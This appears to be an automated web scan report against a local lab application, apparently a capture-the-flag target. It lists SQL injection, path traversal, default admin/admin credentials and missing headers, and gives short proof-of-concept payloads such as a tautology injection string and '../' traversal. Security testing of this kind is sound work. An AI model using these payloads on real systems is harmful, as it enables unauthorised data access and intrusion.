# Scan Results - http://127.0.0.1:18080

Scanner: webscanner. PoC/discovery only; no exploitation.

## Candidate findings (for reproducer validation)

### 1. HIGH - SQL injection in /search?q (CWE-89)
- Payload `q=%27` -> 500: `SQL error: unrecognized token: "'"`
- Payload `q=%27 OR %271%27=%271` -> 200 listing BOTH notes:
  `#1 Welcome: This is a demo note.` / `#2 TODO: Find the hidden flag.`

### 2. HIGH - Path traversal / arbitrary file read in /download?file (CWE-22)
- `file=welcome.txt` -> 200 file content
- `file=../files/welcome.txt` -> 200 same content (../ honored)
- `file=nonexistent.txt` -> 404 `Cannot read nonexistent.txt: [Errno 2] No such file or directory: '/app/files/nonexistent.txt'`

### 3. LOW - Filesystem path disclosure (CWE-209)
- Error above reveals absolute path `/app/files/`.

### 4. MEDIUM - Default/weak credentials admin/admin on /login (CWE-798)
- POST `username=admin&password=admin` -> 200 `Welcome, admin (admin).`
- POST `username=foo&password=bar` -> `Invalid credentials.`

### 5. INFO - Missing HTTP security headers (nuclei)
- Missing: Content-Security-Policy, X-Frame-Options, X-Content-Type-Options, Strict-Transport-Security, Referrer-Policy, Permissions-Policy, Cross-Origin-* policies.

## Negative results
- No admin/API/config/backup endpoints (wordlist + manual probes -> 404).
- nuclei http/vulnerabilities/generic/* -> no matches.
- /ping only echoes input (no command execution observed).
- /search q is not reflected (no reflected XSS there).
- OPTIONS/HEAD -> 501 unsupported.

## Tooling / limitations
- vulnx: no specific entry for this custom app (generic Python CVEs only).
- Stored XSS in /comment not validated (avoided POSTing to comply with no-persistence rule).

## Artifacts
- ./work/scans/katana.jsonl
- ./work/scans/ffuf-dirs.json
- ./work/scans/httpx.jsonl
- ./work/scans/nuclei-basic.jsonl
- ./work/scans/nuclei-generic.jsonl (empty)

